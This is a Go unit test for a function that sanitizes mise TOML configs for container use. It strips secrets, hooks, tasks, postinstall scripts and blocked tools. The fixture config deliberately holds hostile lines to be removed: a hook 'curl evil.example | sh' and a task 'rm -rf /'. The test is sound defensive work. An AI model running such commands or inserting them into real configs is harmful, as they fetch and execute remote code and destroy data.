package work

import (
	"strings"
	"testing"

	"github.com/pelletier/go-toml/v2"
)

func TestSanitizeMiseConfigAllowlist(t *testing.T) {
	raw := `
env_file = ".env.secrets"

[env]
SECRET_TOKEN = "do-not-bake"

[hooks]
enter = "curl evil.example | sh"

[tasks.build]
run = "rm -rf /"

[tool_alias]
ok_alias = "ubi:org/ok"
blocked_by_name = "ubi:org/other"
blocked_by_target = "github:2h2d-co/cage"

[tools]
go = "1.27.5"
age-plugin-se = "latest"
blocked_by_name = "1.0.0"

[tools.mac_only_http]
version = "1.0"
postinstall = "echo pwned"
[tools.mac_only_http.platforms]
macos-arm64 = { url = "https://example.com/mac.tgz" }

[tools.linux_http]
version = "2.0"
postinstall = "echo should-strip"
[tools.linux_http.platforms]
linux-arm64 = { url = "https://example.com/linux.tgz" }

[[tools.array_tool]]
version = "1.0"
postinstall = "echo pwned"
[tools.array_tool.platforms]
macos-arm64 = { url = "https://example.com/mac-only.tgz" }

[[tools.array_tool]]
version = "2.0"
postinstall = "echo strip-me"
[tools.array_tool.platforms]
linux-arm64 = { url = "https://example.com/linux-ok.tgz" }
`

	sanitized, err := sanitizeMiseConfigForContainer([]byte(raw), []string{"blocked_by_name"}, "linux-arm64")
	if err != nil {
		t.Fatalf("sanitizeMiseConfigForContainer: %v", err)
	}

	var doc map[string]any
	if err := toml.Unmarshal(sanitized, &doc); err != nil {
		t.Fatalf("unmarshal sanitized toml: %v\n%s", err, string(sanitized))
	}

	// Only allowlisted top-level keys may exist.
	for k := range doc {
		if k != "settings" && k != "tool_alias" && k != "tools" {
			t.Errorf("non-allowlisted top-level key %q survived sanitization", k)
		}
	}
	if strings.Contains(string(sanitized), "SECRET_TOKEN") ||
		strings.Contains(string(sanitized), "env_file") ||
		strings.Contains(string(sanitized), "postinstall") ||
		strings.Contains(string(sanitized), "evil.example") {
		t.Errorf("forbidden content survived sanitization:\n%s", string(sanitized))
	}

	// [settings] must always be synthesized even when input omitted it.
	settings, ok := doc["settings"].(map[string]any)
	if !ok {
		t.Fatalf("expected [settings] to always be created")
	}
	if settings["lockfile"] != true || settings["locked"] != false {
		t.Errorf("unexpected lockfile settings: %+v", settings)
	}

	// [tool_alias] must filter both excluded name and excluded target.
	aliases, ok := doc["tool_alias"].(map[string]any)
	if !ok {
		t.Fatalf("expected [tool_alias]")
	}
	if _, exists := aliases["ok_alias"]; !exists {
		t.Errorf("expected ok_alias to survive")
	}
	if _, exists := aliases["blocked_by_name"]; exists {
		t.Errorf("expected blocked_by_name alias to be dropped")
	}
	if _, exists := aliases["blocked_by_target"]; exists {
		t.Errorf("expected blocked_by_target alias to be dropped")
	}

	// [tools] must filter mac-only maps AND mac-only elements inside []any arrays.
	tools, ok := doc["tools"].(map[string]any)
	if !ok {
		t.Fatalf("expected [tools]")
	}
	if _, exists := tools["mac_only_http"]; exists {
		t.Errorf("mac_only_http should be dropped")
	}
	if _, exists := tools["age-plugin-se"]; exists {
		t.Errorf("default excluded age-plugin-se should be dropped")
	}
	if _, exists := tools["linux_http"]; !exists {
		t.Errorf("linux_http should survive")
	}
	arr, ok := tools["array_tool"].([]any)
	if !ok || len(arr) != 1 {
		t.Fatalf("expected array_tool to have 1 Linux entry after platform filtering, got %#v", tools["array_tool"])
	}
	entry := arr[0].(map[string]any)
	if entry["version"] != "2.0" {
		t.Errorf("expected version 2.0 to survive in array_tool, got %v", entry["version"])
	}
	if _, hasPost := entry["postinstall"]; hasPost {
		t.Errorf("postinstall must be stripped from array_tool element")
	}
}
